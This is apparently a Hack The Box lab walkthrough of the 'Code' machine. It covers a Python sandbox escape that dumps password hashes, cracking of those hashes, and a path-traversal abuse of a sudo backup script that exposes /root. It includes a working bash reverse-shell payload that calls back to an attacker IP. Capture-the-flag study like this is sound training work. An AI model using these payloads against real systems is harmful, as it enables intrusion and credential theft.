# Hack The Box – Code | Linux Easy
![](images/1.png)
## Introduction

In this walkthrough, we will compromise the Code machine from Hack The Box. The target runs a Python-based online code editor that allows users to execute Python scripts through a web interface.

The initial foothold involves bypassing the application's Python restrictions to extract sensitive information from its database. After recovering a user's password, we gain access to the Linux system.

For privilege escalation, we investigate a backup utility running with root privileges. By exploiting its path validation weakness, we can include restricted directories in a backup archive and ultimately retrieve the root flag.

## Machine Information

| Property | Details |
|---|---|
| Machine | Code |
| Platform | Hack The Box |
| Target IP | 10.10.11.75 |
| Attacker IP | 10.10.14.25 |
| Operating System | Linux |
| Difficulty | Easy |
| Points | 20 |

## 1. Enumeration

### Port Scanning

I began with an Nmap scan to identify the exposed services running on the target.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nmap -sC -sV -oN code_scan.txt 10.10.11.75
```

The scan identified two open ports:

| Port | Service | Details |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.2p1 |
| 5000/tcp | HTTP | Gunicorn / Python |

The SSH service may become useful after discovering valid credentials. I decided to investigate the web application first.

### Web Enumeration

Opening the following URL reveals a Python code execution interface:

```text
http://10.10.11.75:5000
```

The application allows visitors to submit Python scripts and execute them.

I first tested a simple statement:

```python
print("Hello World")
```

The application executed it successfully.

Next, I checked whether Python operating-system modules were accessible:

```python
import os
print(os.getcwd())
```

The application rejected this attempt because certain keywords were restricted.

This indicates that the application uses input filtering to prevent access to potentially dangerous Python functionality.

## 2. Initial Foothold

### Bypassing Python Restrictions

Although modules such as `os`, `subprocess`, and `socket` are restricted, the application's execution environment still exposes database-related objects.

I tested whether the registered user information could be retrieved through the database model.

**Python code submitted through the web editor:**

```python
print([
    (u.id, u.username, u.password)
    for u in User.query.all()
])
```

The application returned the following information:

```text
[
 (1, 'development', '759b74ce43947f5f4c91aeddc3e5bad3'),
 (2, 'martin', '3de6f30c4a09c27fc71932bfc68474be')
]
```

We have successfully obtained two usernames and their corresponding password hashes.

### Cracking the Password Hash

The hashes appear to use the MD5 algorithm. I saved the extracted hashes locally and used Hashcat with the RockYou wordlist.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nano hashes.txt
```

After saving the hashes, execute:

```bash
iamwhoiam@stp369:~$ hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
```

The password for Martin's account was recovered:

```text
martin:nafeelswordsmaster
```

We can now use these credentials to access the target.

## 3. User Flag

There are two possible ways to obtain an interactive shell.

### Method 1: SSH Access

Since SSH is available, I attempted to log in using Martin's recovered credentials.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ ssh martin@10.10.11.75
```

Enter the recovered password:

```text
nafeelswordsmaster
```

After successful authentication, we obtain a shell as Martin.

The user flag is located inside the `app-production` home directory.

**Target Machine:**

```bash
martin@code:~$ cat /home/app-production/user.txt
```

The command displays the user flag.

### Method 2: Reverse Shell Through the Web Application

We can also use the Python code execution vulnerability to establish a reverse shell.

First, start a Netcat listener on the attacker machine.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ nc -lvnp 4444
```

Next, submit the following Python payload through the web editor.

**Python code submitted through the website:**

```python
().__class__.__bases__[0].__subclasses__()[317](
    ['bash -c "bash -i >& /dev/tcp/10.10.14.25/4444 0>&1"'],
    shell=True
)
```

When the payload executes successfully, the target connects back to our listener.

**Attacker Machine:**

```text
iamwhoiam@stp369:~$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.14.25] from (UNKNOWN) ...
```

We now have access as `app-production`.

**Target Machine:**

```bash
app-production@code:~$ whoami
app-production

app-production@code:~$ ls
app  user.txt

app-production@code:~$ cat user.txt
```

The user-level objective is now complete.

## 4. Privilege Escalation

### Investigating Sudo Permissions

After obtaining access as Martin, I checked which commands could be executed with elevated privileges.

**Target Machine:**

```bash
martin@code:~$ sudo -l
```

The output reveals that Martin can execute the following backup script:

```text
/usr/bin/backy.sh
```

This script uses a JSON configuration file to determine which directories should be archived.

Further investigation reveals that its directory validation can be bypassed using a specially crafted path.

### Exploiting the Path Validation

The backup utility permits paths beginning with `/var/`.

However, the following path can bypass the intended restriction:

```text
/var/....//root/
```

The unusual `....//` sequence is handled by the backup utility in a way that allows directory traversal outside the permitted location.

This provides a way to include the root directory in the backup operation.

### Creating the Configuration File

Navigate to the backup directory:

```bash
martin@code:~$ cd /home/martin/backups/
```

Create the configuration file:

```bash
martin@code:~/backups$ cat > task.json <<'EOF'
{
    "destination": "/home/martin/backups/",
    "multiprocessing": true,
    "verbose_log": true,
    "directories_to_archive": [
        "/var/....//root/"
    ]
}
EOF
```

The configuration specifies the destination for the archive and the directory we want the backup utility to process.

### Executing the Backup Script

Now run the backup utility with sudo:

```bash
martin@code:~/backups$ sudo /usr/bin/backy.sh /home/martin/backups/task.json
```

The script executes with root privileges and creates a backup containing the selected directory.

### Extracting the Archive

Once the operation finishes, inspect the backup directory:

```bash
martin@code:~/backups$ ls -lh
```

Locate the newly generated `.tar.bz2` archive.

Extract its contents:

```bash
martin@code:~/backups$ tar -xvjf code_var_...._root_2025_March.tar.bz2
```

The extracted files should include the root directory and its contents.

### Retrieving the Root Flag

Finally, read the root flag from the extracted directory:

```bash
martin@code:~/backups$ cat root/root.txt
```
![](images/2.png)
Successfully retrieving the flag confirms that we have completed the privilege escalation process.

## 5. Conclusion

The Code machine demonstrates how insecure application restrictions and poorly configured privileged scripts can lead to complete system compromise.

We initially exploited the Python code editor to retrieve database credentials. After cracking Martin's password, we obtained SSH access and retrieved the user flag.

For the final stage, we abused a path traversal weakness in the privileged backup utility. By modifying its JSON configuration, we forced it to include the root directory in the backup archive and recovered the root flag.

### Key Learning Points

- **Python Security:** Keyword filtering is not a reliable method of sandboxing untrusted Python code.
- **Database Security:** Sensitive database records should not be exposed through application execution environments.
- **Password Security:** MD5 is unsuitable for securely storing user passwords.
- **Path Traversal:** Incorrect directory validation can allow access to restricted filesystem locations.
- **Linux Privilege Escalation:** Sudo permissions involving scripts and user-controlled configuration files must be carefully restricted.

**Final Result: CODE – PWNED!**

*Disclaimer: This write-up is intended for educational purposes and authorized Hack The Box lab environments.*
